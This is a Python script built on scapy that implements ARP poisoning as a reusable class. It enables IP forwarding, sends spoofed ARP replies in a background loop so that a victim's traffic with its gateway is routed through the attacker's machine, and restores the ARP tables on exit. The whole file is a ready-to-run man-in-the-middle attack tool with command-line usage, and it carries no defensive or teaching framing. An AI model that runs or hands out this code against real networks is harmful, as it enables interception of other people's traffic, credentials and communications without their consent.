from scapy.all import ARP, send, getmacbyip
import threading
import time
import subprocess

class ArpPoisoner:
    """
    Module for executing ARP poisoning in a background thread.
    """
    def __init__(self):
        # This event acts as a switch to cleanly stop the background thread
        self.stop_event = threading.Event()
        self.poison_thread = None

    def enable_forwarding(self):
        """Enables IP forwarding in Linux so traffic passes through the attacker machine."""
        subprocess.call("echo 1 > /proc/sys/net/ipv4/ip_forward", shell=True)
        print("[+] IP forwarding enabled.")

    def disable_forwarding(self):
        """Disables IP forwarding."""
        subprocess.call("echo 0 > /proc/sys/net/ipv4/ip_forward", shell=True)
        print("[-] IP forwarding disabled.")

    def restore(self, target_ip, gateway_ip):
        """Restores the ARP tables of the target and gateway to their original state."""
        target_mac = getmacbyip(target_ip)
        gateway_mac = getmacbyip(gateway_ip)
        
        if target_mac and gateway_mac:
            # Send the correct MAC addresses to fix the poisoned tables
            send(ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=gateway_ip, hwsrc=gateway_mac), count=4, verbose=False)
            send(ARP(op=2, pdst=gateway_ip, hwdst=gateway_mac, psrc=target_ip, hwsrc=target_mac), count=4, verbose=False)
            print(f"[+] ARP tables restored for {target_ip}.")

    def _poison_loop(self, target_ip, gateway_ip):
        """The core loop that runs in the background thread."""
        target_mac = getmacbyip(target_ip)
        gateway_mac = getmacbyip(gateway_ip)
        
        if not target_mac or not gateway_mac:
            print("[!] Could not find MAC addresses. Exiting thread.")
            return

        print(f"[+] ARP Poisoning active: {target_ip} <--> {gateway_ip}")
        
        # Keep sending malicious packets until the stop_event is triggered
        while not self.stop_event.is_set():
            send(ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=gateway_ip), verbose=False)
            send(ARP(op=2, pdst=gateway_ip, hwdst=gateway_mac, psrc=target_ip), verbose=False)
            time.sleep(2)

    def start(self, target_ip, gateway_ip):
        """Starts the IP forwarding and launches the poisoning thread."""
        self.enable_forwarding()
        self.stop_event.clear() # Ensure the stop switch is off
        
        # Create and start the daemon thread
        self.poison_thread = threading.Thread(target=self._poison_loop, args=(target_ip, gateway_ip))
        self.poison_thread.daemon = True
        self.poison_thread.start()

    def stop(self, target_ip, gateway_ip):
        """Signals the thread to stop, restores the network, and disables forwarding."""
        print("\n[!] Stopping ARP Poisoning...")
        self.stop_event.set() # Flip the switch to break the while loop
        
        if self.poison_thread:
            self.poison_thread.join() # Wait for the thread to fully close
            
        self.restore(target_ip, gateway_ip)
        self.disable_forwarding()

# --- Small test block so you can test it independently ---
if __name__ == "__main__":
    import sys
    if len(sys.argv) != 3:
        print("Usage: sudo python3 arp_poison.py <target_ip> <gateway_ip>")
        sys.exit(1)
        
    poisoner = ArpPoisoner()
    try:
        poisoner.start(sys.argv[1], sys.argv[2])
        # We need a dummy loop here just to keep the main program alive while the thread runs
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        poisoner.stop(sys.argv[1], sys.argv[2])
